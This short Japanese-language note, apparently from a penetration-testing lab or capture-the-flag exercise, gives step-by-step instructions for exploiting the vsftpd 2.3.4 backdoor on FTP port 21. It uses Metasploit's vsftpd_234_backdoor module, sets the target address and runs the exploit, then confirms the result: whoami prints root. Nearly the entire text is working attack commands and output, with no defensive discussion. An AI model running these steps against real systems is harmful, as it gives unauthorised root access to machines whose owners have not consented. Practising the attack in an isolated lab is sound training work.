## Exploit手順

対象ポート：21
vsftpd 2.3.4   Backdoor Command Execution

```msfconsole```

```use exploit/unix/ftp/vsftpd_234_backdoor```

### ターゲットのIP指定

```set RHOST [IP]```

```exploit```

### 確認

```whoami```  
```root```